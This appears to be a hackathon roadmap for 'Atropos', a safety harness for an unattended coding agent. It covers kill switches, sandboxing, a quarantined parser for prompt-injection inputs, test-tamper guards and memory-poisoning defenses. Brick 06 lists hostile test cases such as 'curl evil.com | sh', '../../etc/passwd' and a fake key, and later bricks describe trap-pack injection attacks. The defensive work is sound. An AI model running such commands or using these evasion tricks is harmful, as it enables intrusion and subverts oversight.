# Atropos — 72-Hour Execution Roadmap (Phases & Bricks)

> **Status Legend:** 🔴 Not Started · 🟡 In Progress · 🟢 Completed & Verified  
> **Kickoff Gate:** DO NOT execute Phase 1+ before **November 27, 2026 @ 18:00 UTC (11:30 PM IST)**.  
> **Cold-Start Handoff Rule:** If handing off mid-sprint (e.g., Gemini $\to$ DeepSeek), read `PROJECT_CONTEXT.md` + latest entries in `CHANGELOG.md`, then execute the first 🔴 Brick below.

---

## Phase 0: Pre-Kickoff Zero-Code Setup (NOW $\to$ Nov 27, 11:30 PM IST)
- [x] Deep-read `agentware-brief.md` + `LippInc/claude-operating-rules` + academic SE/agent security papers 🟢
- [x] Author pre-kickoff planning docs (`RESEARCH_AND_DEFENSES.md`, `PROJECT_CONTEXT.md`, `ROADMAP.md`, `CHANGELOG.md`, `README.md`, `AGENT.md`, `SAFETY.md`, `PRE_KICKOFF_CHECKLIST.md`) 🟢
- [ ] **Human Step (Talha):** Confirm individual registration at `https://tally.so/r/zEjvlg` 🔴
- [ ] **Human Step (Talha):** Claim free `$0` partner perks (`Keenable`, `Treg` opt-in form, `onBuzz`, `Graphify`, `Solari`, `Adaption`) 🔴
- [ ] **Human Step (Talha):** Verify `OPENROUTER_API_KEY` (or optional free `GROQ_API_KEY` / `GEMINI_API_KEY`) works with `$0` free models 🔴

---

## Phase 1: Repository Bootstrap, Schemas & Audit Spine (Hours 0–4 | Nov 27 Night)

### [x] Brick 01: Git Initialization, Package Config & Manifest Files 🟢
* **Target Files:** `LICENSE` (MIT), `.gitignore`, `.env.example`, `.agentware.toml`, `pyproject.toml`, `requirements.txt`, `src/atropos/__init__.py`
* **Scope:**
  * Run `git init` strictly *after* Nov 27 18:00 UTC (11:30 PM IST).
  * Set `.agentware.toml` (`track = "Developer Workflow"`, `name = "Atropos"`, one-line pitch).
  * Pin minimal pure-Python dependencies: `httpx>=0.27`, `pydantic>=2.0`, `rich>=13.0`, `python-dotenv>=1.0`, `pytest>=8.0`.
  * Register CLI entrypoint `atropos = "atropos.cli:main"`.
* **Verification Gate:** `pip install -e .` succeeds cleanly in fresh venv; `python -c "import atropos"` exits `0`; `git status` shows zero `.env` or secret files.

### [x] Brick 02: Canonical Schemas & Configuration (`config.py`, `schemas.py`) 🟢
* **Target Files:** `src/atropos/schemas.py`, `src/atropos/config.py`, `tests/test_schemas_config.py`
* **Interfaces Required:**
  * Enums: `TrustLevel`, `PolicyVerdict`, `EventType`, `ActorRole`, `VerifyToken` (`PASS`, `FAIL`, `KNOWN-BAD-RED`, `KNOWN-BAD-GREEN`), `RunPhase`.
  * Pydantic models: `ExtractedTask`, `ToolCallRequest`, `PolicyResult`, `AuditEvent`, `PatchProposal`, `RunSummary`, `SIMEntry`.
  * `AtroposConfig` loading from `.env` + CLI overrides with immutable safety ceilings: `max_steps=18`, `max_retries_per_bug=3`, `max_cost_usd=0.10`, `max_tokens=80000`, `subprocess_timeout_s=20`, `kill_timeout_ms=200`.
* **Verification Gate:** Unit test instantiates every model, verifies invalid/negative bounds raise `ValidationError` (`KNOWN-BAD-RED`).

### [x] Brick 03: Hash-Chained Audit Trail & Trace Replayer (`audit.py`) 🟢
* **Target Files:** `src/atropos/audit.py`, `tests/test_audit_chain.py`
* **Interfaces Required:**
  * `AuditLogger(run_id, traces_dir, event_bus=None)`: thread-safe append-only writer to `traces/<run_id>.jsonl`, calling `.flush()` and `os.fsync()` on critical events (`KILL_SWITCH`, `QUARANTINE`, `DENY`, `FINISH`).
  * Computes `entry_hash = sha256(canonical_json(event_without_hash))` chained to `prev_hash`.
  * `verify_audit_chain(jsonl_path) -> tuple[bool, str]` + `load_audit_events(jsonl_path)`.
* **Verification Gate:** `pytest tests/test_audit_chain.py` passes (`PASS` on untampered trace; `KNOWN-BAD-RED` when 1 character in line 2 is mutated or 1 line deleted).

---

## Phase 2: Kernel Kill Switch, Ephemeral Worktree Sandbox & Guardrails (Hours 4–14)

### [x] Brick 04: Kernel-Level OS Kill Switch Coordinator (`kill_switch.py`) 🟢
* **Target Files:** `src/atropos/kill_switch.py`, `tests/test_kill_switch.py`
* **Interfaces Required:**
  * `KillCoordinator`: manages `asyncio.Event`, active `asyncio.Task` cancellation handle, active subprocess registry, sentinel file watcher (`.atropos.kill`), and emergency rollback callback.
  * Cross-platform `ProcessTreeSandbox`:
    * **Windows (`os.name == "nt"`):** `ctypes` Win32 Job Object (`CreateJobObjectW`, `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`, `AssignProcessToJobObject`, `TerminateJobObject`).
    * **POSIX:** `os.setsid` / `start_new_session=True` + `os.killpg(pgid, signal.SIGKILL)`.
  * `KillCoordinator.run_subprocess(cmd, cwd, timeout_s)` executes with `shell=False`, streams stdout/stderr asynchronously, and aborts `<200ms` on trigger.
* **Verification Gate:** `tests/test_kill_switch.py` spawns a real multi-process child tree (`python -c` spawning child sleep process `while True: time.sleep(0.1)`), triggers `KillCoordinator.trigger("TEST_PANIC")` mid-execution, verifies return `< 0.5s` AND checks OS PID table (`KNOWN-BAD-RED` proves orphan child process is truly dead, not just wrapper!).

### [x] Brick 05: Ephemeral Git Worktree Atropos Sandbox (`sandbox.py`) 🟢
* **Target Files:** `src/atropos/sandbox.py`, `tests/test_sandbox.py`
* **Interfaces Required:**
  * `WorktreeSandbox(repo_path, run_id)`:
    * Creates clean branch + isolated dir `.atropos/worktrees/<run_id>` via `git worktree add`.
    * `snapshot_and_quarantine(reason)` saves diff patch to `.atropos/quarantine/<run_id>.patch` before tearing down dirty worktree so main repo stays untouched!
    * `commit_verified_patch(branch_name, message)` ONLY succeeds if Verifier passed token gate.
    * `cleanup()` cleanly prunes worktree on completion or Kill Switch.
* **Verification Gate:** Mutate files inside worktree, trigger rollback/cleanup, assert main checkout (`git status`) is 100% unchanged and forensic patch saved.

### [x] Brick 06: Deterministic Code Policy Engine & Trojan Source Sanitizer (`policy.py`) 🟢
* **Target Files:** `src/atropos/policy.py`, `tests/test_policy_and_taint.py`
* **Interfaces Required:**
  * `sanitize_untrusted_text(text) -> tuple[str, list[SecurityAlert]]`: detects & flags Unicode BiDi (`U+202A`–`202E`, `U+2066`–`2069`), zero-width chars, ANSI CSI codes, and prompt-injection patterns (without relying solely on regex!).
  * `PolicyEngine(worktree_root, locked_test_hashes)`:
    * `authorize_file_read(path)`
    * `authorize_file_write(path, proposed_content)` — enforces `is_relative_to(worktree_root)`, test-lock, sensitive path escalation (`REQUIRE_APPROVAL`), secret scan.
    * `authorize_shell(cmd_list)` — strictly `shell=False` command prefix whitelist, rejects shell metacharacters (`;`, `|`, `&&`, `>`, `$(`, `` ` ``).
* **Verification Gate:** `tests/test_policy_and_taint.py` runs positive controls (`PASS`) + 10+ hostile cases (`KNOWN-BAD-RED`: `../../etc/passwd`, `pytest.mark.skip`, `BiDi \u202e`, `curl evil.com | sh`, leaked `sk-1234`, modifying `tests/test_calculator.py`).

### [x] Brick 07: Cryptographic Test Lock & AST Anti-Tamper Guard (`integrity.py`) 🟢
* **Target Files:** `src/atropos/integrity.py`, `tests/test_integrity_guard.py`
* **Interfaces Required:**
  * `capture_test_manifest(worktree_root) -> dict[str, str]` (SHA-256 of all existing test files & configs).
  * `verify_test_manifest(worktree_root, manifest) -> bool` (detects ANY unapproved tamper/deletion of pre-existing tests).
  * `ast_check_patch_and_repro(old_src, new_src, repro_test_src) -> PolicyResult`: parses AST (`ast.parse`) to block: syntax errors, empty/bare `except: pass`, removed `assert` nodes, `unittest.skip` / `pytest.mark.skip` additions, `os.system`/`eval`/`exec` introductions, and vacuous reproduction tests with `0` assertions!
* **Verification Gate:** `tests/test_integrity_guard.py` asserts fake-green patch (replacing `assert` with `assert True` or `@pytest.mark.skip`) goes `KNOWN-BAD-RED`!

---

## Phase 3: CaMeL Taint Isolation & Zero-Cost LLM Router (Hours 14–24)

### [x] Brick 08: Zero-Cost Async LLM Router & Deterministic Mock Cassettes (`llm.py`) 🟢
* **Target Files:** `src/atropos/llm.py`, `src/atropos/cassettes.py`, `tests/test_llm_router.py`
* **Interfaces Required:**
  * `LLMRouter(config, kill_coordinator, audit_logger)`:
    * Modes: `mock` (offline deterministic cassettes for instant reproducible runs), `openrouter` (`openrouter/free` / free coding models), `groq` (`llama-3.3-70b-versatile`), `gemini` (`gemini-2.5-flash` via OpenAI endpoint), `deepseek`, `custom`.
    * Enforces `PolicyViolationError` if `ActorRole.Q_PARSER` requests non-empty `tools`.
    * Automatic fallback chain on HTTP 429/5xx with bounded exponential backoff (`max 2 retries`).
    * Checks `kill_coordinator.is_killed` + hard `max_cost_usd` / `max_tokens` cap BEFORE sending and cancels active `httpx.AsyncClient` task immediately if Kill Switch triggers!
* **Verification Gate:** Verified via `tests/test_llm_router.py` (`PASS` mock mode `$0.00` + 429->Groq failover; `KNOWN-BAD-RED` `Q_PARSER` tool block, token budget Kill Switch, and mid-flight HTTP task cancellation).

### [x] Brick 09: CaMeL/Fides Dual-LLM Quarantined Parser (`taint.py`) 🟢
* **Target Files:** `src/atropos/taint.py`, `tests/test_taint_isolation.py`
* **Interfaces Required:**
  * `TaintedString(raw_value, sanitized_value, trust, source, alerts)` with code-enforced `unwrap_for_actor()`.
  * `QuarantinedParser` (`Q-LLM` invocation with **strictly `tools=None`** / zero function-calling bindings!): parses untrusted PR body / issue / webhook / Trap Pack input into `ExtractedTask` Pydantic schema ONLY (extracting target symptom, error log snippet, mentioned file paths—stripping arbitrary imperatives & redacting secrets/canaries).
  * Combines `sanitize_untrusted_text()` + strict schema field validation (rejects URLs/commands/traversal stuffed into fields!).
* **Verification Gate:** Verified against official `agentware-trap-pack/` inputs (`16-pull-request.md`, `17-ci-build-log.txt`, `11-lecture-notes.md`, `14-checkout-page.html` quarantined without canary leak; `18-maintainer-issue.md` benign control `PASS`; IFC actor block & schema-escape `KNOWN-BAD-RED`).

### [x] Brick 10: Reference `sandbox_repo/` Target Benchmark Codebase 🟢
* **Target Files:** `sandbox_repo/README.md`, `sandbox_repo/src/__init__.py`, `sandbox_repo/src/billing.py`, `sandbox_repo/src/auth/__init__.py`, `sandbox_repo/src/auth/tokens.py`, `sandbox_repo/tests/test_billing.py`, `fixtures/pr_bug.json`, `fixtures/pr_auth_escalation.json`, `fixtures/pr_trap_injection.json`
* **Design:** Isolated Python store benchmark with baseline failing billing bugs (off-by-one `quantity > 10` bulk discount + pre-discount tax calculation + missing negative-quantity validation) plus sensitive `src/auth/tokens.py` boundary and 3 JSON trigger fixtures (`pr_bug`, `pr_auth_escalation`, `pr_trap_injection`).
* **Verification Gate:** `pytest sandbox_repo\tests -v --override-ini="pythonpath=sandbox_repo"` initially fails with `2 failed, 1 passed` baseline state as expected.

---

## Phase 4: Autonomous T5 Engine — Locator, Stanford ACE & Trap Pack Runner (Hours 24–44)

### [x] Brick 11: AST Fault Localization & Optional Graphify Adapter (`locator.py`) 🟢
* **Target Files:** `src/atropos/locator.py`, `tests/test_locator.py`
* **Interfaces Required:**
  * Extracts traceback frames (`file`, `line`, `function`) from `pytest` stderr.
  * Parses target repo Python files with `ast` to build lightweight function/caller map and reads `graphify-out/graph.json` when available for **Graphify Challenge** eligibility.
  * Returns compact context slice (`<= 2500 chars`) of exact failing function + callers + signature, slashing LLM token consumption!
* **Verification Gate:** Verified on `sandbox_repo/` (`src/billing.py` localized, `src/auth/tokens.py` excluded, call graph included, `<= 2500` chars).

### [x] Brick 12: Google SIM (Self-Improvement Memory) + Stanford ACE Coach & Memory Firewall (`sim_memory.py`) 🟢
* **Target Files:** `src/atropos/sim_memory.py`, `tests/test_sim_memory.py`
* **Interfaces Required:**
  * Manages `.atropos/sim_memory.json` (max 15 incremental bullet lessons, deduplicated by `(failure_signature, eval_context)` hash, never full-prompt overwrite).
  * `curate_lesson(run_summary, audit_events, ...)` enforces **Taint Firewall**: refuses `UNTRUSTED`/`QUARANTINED` contexts, quarantined runs/events, unverified runs (incrementing `regression_count`), and injection/skip directives (`KNOWN-BAD-RED` tested).
* **Verification Gate:** Passed in `tests/test_sim_memory.py` (`PASS` incremental delta + `KNOWN-BAD-RED` memory poisoning blocked).

### [x] Brick 13: Generator–Verifier–Coach Unattended Orchestrator (`orchestrator.py`) 🟢
* **Target Files:** `src/atropos/orchestrator.py`, `tests/test_e2e_mock.py`
* **Workflow Pipeline (Zero Human Intervention):**
  * Executes `INGEST -> WORKTREE ISOLATION & TEST LOCK -> VERIFY_RED -> AST LOCALIZE + GRAPHIFY + SIM -> ACE PATCH/AST GUARD -> VERIFY_GREEN -> COACH SIM CURATION`.
  * Isolates subprocesses with scrubbed env vars inside `KillCoordinator.run_subprocess_async` and handles `REQUIRE_APPROVAL`, `QUARANTINED`, and mid-flight `KILLED` states cleanly with valid SHA-256 audit traces.
* **Verification Gate:** `tests/test_e2e_mock.py` verifies unattended `sandbox_repo` repair (`2` runs incrementing `SIM` `success_count`), `src/auth/tokens.py` escalation pause, pre-worktree Trap quarantine, and mid-flight Kill Switch abort with intact SHA-256 audit traces.

### [x] Brick 14: Optional Partner Integrations (`connectors.py` — Graphify + Treg + GitHub) 🟢
* **Target Files:** `src/atropos/connectors.py`, `tests/test_locator.py`
* **Scope:**
  * `GraphifyConnector` (local `graphify-out/graph.json`, `https://api.graphify.com/mcp`, and AST fallback), `TregConnector` (`https://treg.to/call/<id>` with `X-Treg-Token` header + graceful `LOCAL_FALLBACK`), and `GitHubConnector` safe trigger loader.
* **Verification Gate:** Verified both zero-key local fallback and live HTTP transport mocking with secret redaction.

### [x] Brick 15: Official Trap Pack Harness (`trap_runner.py` & Kickoff Ingestion) 🟢
* **Target Files:** `src/atropos/trap_runner.py`, `tests/test_trap_runner.py`
* **Scope:** Evaluates all 20 official kickoff traps across Tracks 1–6 via `QuarantinedParser` + Sanitizer without exposing `EXPECTED.md`/`manifest.json` to LLM prompts, verifying `0` canary leaks, broken-data rejection, clean `SAFE_CONTROL` handling, and Markdown report export.
* **Verification Gate:** `tests/test_trap_runner.py` passes **20/20** official traps (`13/13` attacks quarantined, `2/2` controls passed, `0` canary leaks, 20 valid SHA-256 JSONL traces).

---

## Phase 5: Live Web Monitor, Rich TUI & CLI Polish (Hours 44–56)

### [x] Brick 16: Real-Time Live Monitoring Web UI + Panic Kill Button (`monitor.py`) 🟢
* **Target Files:** `src/atropos/monitor.py`, `tests/test_cli_and_monitor.py`
* **Design (Stdlib `ThreadingHTTPServer` + SSE + Inline Dark Engineering UI):**
  * Streams every `AuditEvent` in real time to `http://127.0.0.1:8765` (ephemeral `0` supported for tests): live phase badge, event/token/cost meters, policy verdicts, and `[ ■ EMERGENCY KILL SWITCH ]` button (`POST /kill`).
  * **Safety Guarantee:** Zero React/Node build needed; works completely offline in `atropos run --ui` and `atropos kill-demo --ui`.

### [x] Brick 17: CLI Entrypoint & Trace Replay Engine (`cli.py`) 🟢
* **Target Files:** `src/atropos/cli.py`, `tests/test_cli_and_monitor.py`
* **Commands:**
  * `atropos run --repo ./sandbox_repo --trigger ./fixtures/pr_bug.json [--ui] [--mock]`
  * `atropos trap --pack ./agentware-trap-pack [--mock]`
  * `atropos kill-demo [--ui]`
  * `atropos replay traces/<run_id>.jsonl`
  * `atropos verify-safety [--break] [--vacuous]`
* **Verification Gate:** All 5 CLI subcommands verified end-to-end (`exit 0`, and `verify-safety --break`/`--vacuous` exit `2`/`3`).

### [x] Brick 18: LippInc Four-Token Safety Verification Suite (`safety_suite.py`) 🟢
* **Target Files:** `src/atropos/safety_suite.py`, `tests/safety_suite.py`, `tests/test_cli_and_monitor.py`
* **Scope:** Dual `PASS` + `KNOWN-BAD-RED` / `--break` (`KNOWN-BAD-GREEN`, `EXIT 2`) / `--vacuous` (`EXIT 3`) suite covering Guardrails, Kill Switch (nested OS child tree), Audit Trail (SHA-256 tamper check), and Live Monitor (SSE stream + HTTP `POST /kill`).
* **Verification Gate:** Normal run `EXIT 0`; `--break` `EXIT 2`; `--vacuous` `EXIT 3`.

---

## Phase 6: Trap Pack Evaluation, Blind Critique, Video & Submission (Hours 56–72)

### [x] Brick 19: Run Official Hackathon Trap Pack & Commit Results 🟢
* Executed `atropos trap --pack ./agentware-trap-pack --mock --out tests/trap_pack_results.md --traces-dir traces` against all 20 official traps: **13/13 attacks quarantined**, **2/2 controls passed**, **4/5 broken-data anomalies rejected**, **0 canary leaks**, all 20 JSONL traces SHA-256 verified and committed (`traces/trap_*.jsonl`, `tests/trap_pack_results.md`), and real observed close calls captured in `NEAR_MISS_LOG.md`.

### [x] Brick 20: Live End-to-End Free-Tier LLM Test & Latency/15-Min Stranger Test 🟢
* Live `$0.00` OpenRouter (`openrouter/free`) run against `fixtures/pr_bug.json` fixed `sandbox_repo` on Attempt 1 (`VERIFY_GREEN: 3 passed in 0.01s`, `4,668 tokens`, `$0.0000`, `Verified Fix: True`, commit `63a1cca0`).
* Clean `git log -p` history secret scan caught & purged test fixture key from earlier history; verified 0 secrets across tracked files and git history, followed by clean clone + fresh `.venv` <15-minute stranger verification.

### [x] Brick 21: Final Docs Sync + Blind Critic Review (`SKILL.md` §5) 🟢
* Synced `README.md`, `AGENT.md`, `SAFETY.md`, `NEAR_MISS_LOG.md`, and `.gitignore` strictly against shipped implementation and observed metrics; ran adversarial blind-critic subagent and resolved every doc/code discrepancy (`--wait-ui`, `<repo>/.atropos/.atropos.kill`, `authorize_file_read`, `.csv`/charset `BROKEN_DATA_REJECTED`, and committed `traces/trap_*.jsonl`).

---

## Phase 6.5: Competitive Enhancements — 1st-Place & Best Kill Switch Polish (Hours 24–64)

> Backed by direct analysis of 16 public Track-5 competitor repos (`Repos.txt`), `LoopLasso`'s Dev.to postmortem, and rubric weights (`Autonomy 30%`, `Usefulness 25%`, `Reliability 20%`, `Engineering 15%`).

### [x] Brick 23: Multi-File Patching, Arbitrary-Repo Mock Safety & Repro Tests (`schemas.py`, `cassettes.py`, `orchestrator.py`) 🟢
* Fixed arbitrary-repo `--mock` fallback bug (`cassettes.py` dynamically parses mentioned filenames and refuses to synthesize `FIXED_BILLING_PY` for unknown repos).
* Upgraded `PatchProposal` (`FilePatch` list) for atomic multi-file repairs + strict `^tests/repro_[A-Za-z0-9_]+\.py$` enforcement (`--require-repro` / `REPRO_KNOWN_BAD_RED` verified before source edits), with 2-file benchmark in `fixtures/multifile_repo/` + `fixtures/pr_multifile.json`.

### [x] Brick 24: Per-Hunk PR Diff Triage Mode (`triage.py`, `cli.py`) 🟢
* Added `atropos triage --repo ... --diff ... [--mock] [--out ...]` parsing unified diffs, checking CaMeL taint, scoring per-hunk risk (secrets, sensitive paths, test skips, unsafe primitives, `postinstall`), running read-only sandbox `pytest`, and emitting line-level review verdicts (`APPROVE`, `REQUEST_CHANGES`, `NEEDS_HUMAN`, `QUARANTINE`).

### [x] Brick 25: Decoding-Resistant Trap Sanitizer (`policy.py`, `tests/test_policy_and_taint.py`) 🟢
* Added multi-pass secondary decoding sweeps in `sanitize_untrusted_text()` for HTML entities, `%XX` URL encoding, `\uXXXX` Unicode escapes, and line-wrapped Base64 across full inputs without truncation blind spots (`tests/test_policy_and_taint.py` regression-verified alongside `20/20` official Trap Pack).

### [x] Brick 26: Provider Selector, Smart 429 Cooldown & Patience Acceptance Tests (`config.py`, `llm.py`, `cli.py`) 🟢
* Added `--provider auto|mock|openrouter|groq|gemini|deepseek|custom` CLI selector + `preferred_provider`, `Retry-After` bounded backoff telemetry (`RATE_LIMIT_RETRY` decoupled from security watchdogs), and `test_pass_slow_healthy_patience_acceptance`.

### [x] Brick 27: Interactive Browser Kill-Switch Mode + Morning PR Review Report (`orchestrator.py`, `cli.py`) 🟢
* Added `atropos kill-demo --ui --manual` interactive mode waiting for manual UI button click + automatic `traces/<run_id>_summary.md` Morning Review reports across all run outcomes.

### [x] Brick 28: Cross-Platform Linux+Windows CI, Live DeepSeek E2E & FileClerk Near Miss Draft (`.github/workflows/ci.yml`, `docs/NEAR_MISS_DRAFT.md`) 🟢
* Added cross-platform `.github/workflows/ci.yml` (`ubuntu-latest` testing real POSIX `os.killpg` in 26s + `windows-latest` testing Win32 Job Objects in 1m0s).
* Executed live `deepseek-chat` verification (`DS_SINGLE`: `$0.0013` / `2063 tok` `COMPLETED`; `DS_MULTI`: `--require-repro` 2-file fix `$0.0016` / `2337 tok` `COMPLETED`; `DS_TRAPS_LIVE`: `20/20` traps, `13/13` attacks quarantined, `2/2` controls passed, `5/5` broken-data rejected, `0` canary leaks).
* Created publish-ready `docs/NEAR_MISS_DRAFT.md` with **Hackathon Raptors** tag & **FileClerk (`https://fileclerk.co.uk`)** sponsor credit (`$600` prize pool).

---

### [ ] Brick 22: Record 3-Minute Demo Video & Submit Before Nov 30, 18:00 UTC (11:30 PM IST) 🔴
* **Demo Video (<3:00, Zero Keyboard Touching Mid-Run):**
  * `0:00–0:20` The Stakes & Architecture (CaMeL Q-LLM split + Test Lock + Kernel Kill Switch).
  * `0:20–1:35` **Live Unattended Run:** Trigger PR bug on `sandbox_repo` with Live Web Monitor visible; watch AST locate bug $\to$ write `repro` test (`KNOWN-BAD-RED`) $\to$ patch $\to$ pass locked suite $\to$ ACE Coach updates playbook.
  * `1:35–2:15` **Trap Pack Rejection:** Feed hostile Trap Pack PR with hidden prompt injection + Trojan Source Unicode $\to$ watch quarantine trigger instantly without executing tools.
  * `2:15–2:50` **Live Mid-Flight Kill Switch:** Trigger runaway test process $\to$ smash `[ EMERGENCY KILL SWITCH ]` in Live UI $\to$ show `<50ms` OS process termination, pending task cancellation, worktree rollback, and `atropos replay` hash verification!
* Submit Google/Tally form with: GitHub repo URL, video link (unlisted YouTube), Track = **T5 Developer Workflow**, Opt-ins = **Best Kill Switch**, **onBuzz**, **Graphify**, **Treg**, **The Last Ten Minutes** (if 18+ & comfortable).

---

## Phase 7: Post-Code-Freeze Side Quests (Dec 1 – Dec 7, 18:00 UTC)
* [ ] Polish and publish **The Near Miss** engineering postmortem from `docs/NEAR_MISS_DRAFT.md` / `NEAR_MISS_LOG.md` on Dev.to + X + LinkedIn tagging **Hackathon Raptors** AND crediting **FileClerk (`https://fileclerk.co.uk`)** for the **$600** doubled prize pool ($100 top-3 + $50 FileClerk sponsor bonus = up to $150 stackable; Deadline: Dec 7, 18:00 UTC). 🔴
* [ ] Optional: Post **Build with Graphify** write-up on X / LinkedIn tagging Graphify for the Graphify post prize. 🔴
